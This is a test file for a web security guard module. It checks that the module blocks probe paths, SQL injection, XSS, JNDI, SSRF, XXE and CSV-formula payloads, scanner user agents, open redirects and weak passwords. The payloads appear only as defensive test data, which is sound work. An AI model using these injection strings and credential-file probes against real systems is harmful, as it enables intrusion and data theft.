import { describe, expect, it } from "vitest";
import {
  evaluatePasswordSecurity,
  isAllowedWebMethod,
  isBlockedAttackQuery,
  isBlockedProbePath,
  isBlockedScannerUserAgent,
  isBlockedSecurityHeader,
  isWeakPin,
  sanitizeCsvCell,
  sanitizeRedirectPath,
} from "../security-guard";

describe("web cybersecurity hardening guards", () => {
  it("blocks common exploit & scanner probes while allowing normal NUSARTA routes", () => {
    expect(isBlockedProbePath("/.env")).toBe(true);
    expect(isBlockedProbePath("/.git/config")).toBe(true);
    expect(isBlockedProbePath("/wp-login.php")).toBe(true);
    expect(isBlockedProbePath("/wp-admin/install.php")).toBe(true);
    expect(isBlockedProbePath("/phpmyadmin/index.php")).toBe(true);
    expect(isBlockedProbePath("/backup.sql")).toBe(true);
    expect(isBlockedProbePath("/../../etc/passwd")).toBe(true);
    expect(isBlockedProbePath("/%2e%2e/secret")).toBe(true);
    expect(isBlockedProbePath("/.aws/credentials")).toBe(true);
    expect(isBlockedProbePath("/.ssh/id_rsa")).toBe(true);
    expect(isBlockedProbePath("/backup.zip")).toBe(true);
    expect(isBlockedProbePath("/server-status")).toBe(true);
    expect(isBlockedProbePath("/upload-keystore.jks")).toBe(true);

    expect(isBlockedProbePath("/")).toBe(false);
    expect(isBlockedProbePath("/download")).toBe(false);
    expect(isBlockedProbePath("/app")).toBe(false);
    expect(isBlockedProbePath("/.well-known/security.txt")).toBe(false);
  });

  it("blocks unused Server Action and middleware-subrequest spoofing headers", () => {
    expect(
      isBlockedSecurityHeader((k) => (k === "next-action" ? "abc123" : null)),
    ).toBe(true);
    expect(
      isBlockedSecurityHeader((k) => (k === "x-middleware-subrequest" ? "middleware" : null)),
    ).toBe(true);
    expect(isBlockedSecurityHeader(() => null)).toBe(false);
  });

  it("allows only read-only HTTP methods on web worker routes", () => {
    expect(isAllowedWebMethod("GET")).toBe(true);
    expect(isAllowedWebMethod("HEAD")).toBe(true);
    expect(isAllowedWebMethod("OPTIONS")).toBe(true);
    expect(isAllowedWebMethod("POST")).toBe(false);
    expect(isAllowedWebMethod("TRACE")).toBe(false);
    expect(isAllowedWebMethod("DELETE")).toBe(false);
  });

  it("neutralizes CSV formula injection payloads and strips control characters", () => {
    expect(sanitizeCsvCell('=CMD|\' /C calc\'!A0')).toBe('\'=CMD|\' /C calc\'!A0');
    expect(sanitizeCsvCell("+HYPERLINK(\"http://evil.test\")")).toBe(
      '\'+HYPERLINK("http://evil.test")',
    );
    expect(sanitizeCsvCell("@SUM(A1:A10)")).toBe("'@SUM(A1:A10)");
    expect(sanitizeCsvCell("GoFood\u0000 Ayam Geprek")).toBe("GoFood Ayam Geprek");
    expect(sanitizeCsvCell("-50000")).toBe("-50000");
  });

  it("rejects weak or breached passwords and accepts strong combinations", () => {
    expect(evaluatePasswordSecurity("123456").ok).toBe(false);
    expect(evaluatePasswordSecurity("password").ok).toBe(false);
    expect(evaluatePasswordSecurity("12345678").ok).toBe(false);
    expect(evaluatePasswordSecurity("nusarta123").ok).toBe(false);
    expect(evaluatePasswordSecurity("abcdefgh").ok).toBe(false);

    expect(evaluatePasswordSecurity("Nusarta2026!").ok).toBe(true);
    expect(evaluatePasswordSecurity("Nusarta2026!").strength).toBe("strong");
    expect(evaluatePasswordSecurity("kopi2026").ok).toBe(true);
  });

  it("blocks SQLi, XSS, command-injection queries and offensive pentest scanners", () => {
    expect(isBlockedAttackQuery("?q=1%20UNION%20SELECT%20password%20FROM%20users")).toBe(true);
    expect(isBlockedAttackQuery("?q=1+UNION+SELECT+password+FROM+users")).toBe(true);
    expect(isBlockedAttackQuery("?q=1/**/UNION/**/SELECT/**/1")).toBe(true);
    expect(isBlockedAttackQuery("?next=<script>alert(1)</script>")).toBe(true);
    expect(isBlockedAttackQuery("?file=/etc/passwd")).toBe(true);
    expect(isBlockedAttackQuery("?q=${jndi:ldap://evil.test/a}")).toBe(true);
    expect(isBlockedAttackQuery("?q={{7*7}}")).toBe(true);
    expect(isBlockedAttackQuery("?filter[$ne]=1")).toBe(true);
    expect(isBlockedAttackQuery("?url=http://169.254.169.254/latest/meta-data/")).toBe(true);
    expect(isBlockedAttackQuery("?xml=<!ENTITY xxe SYSTEM 'file:///etc/passwd'>")).toBe(true);
    expect(isBlockedAttackQuery("?code=abc123&type=recovery")).toBe(false);

    expect(isBlockedScannerUserAgent("sqlmap/1.8.2#stable")).toBe(true);
    expect(isBlockedScannerUserAgent("Nikto/2.1.6")).toBe(true);
    expect(isBlockedScannerUserAgent("Nuclei - Open-source project")).toBe(true);
    expect(isBlockedScannerUserAgent("ffuf/2.1.0")).toBe(true);
    expect(
      isBlockedScannerUserAgent(
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/128.0.0.0",
      ),
    ).toBe(false);
  });

  it("blocks external open-redirect targets and weak predictable 6-digit PINs", () => {
    expect(sanitizeRedirectPath("/app")).toBe("/app");
    expect(sanitizeRedirectPath("/download?tab=manual")).toBe("/download?tab=manual");
    expect(sanitizeRedirectPath("https://evil.example/phish")).toBe("/app");
    expect(sanitizeRedirectPath("//evil.example/phish")).toBe("/app");
    expect(sanitizeRedirectPath("/\\evil.example")).toBe("/app");

    expect(isWeakPin("000000")).toBe(true);
    expect(isWeakPin("123456")).toBe(true);
    expect(isWeakPin("654321")).toBe(true);
    expect(isWeakPin("345678")).toBe(true);
    expect(isWeakPin("121212")).toBe(true);
    expect(isWeakPin("482917")).toBe(false);
    expect(isWeakPin("739205")).toBe(false);
  });
});
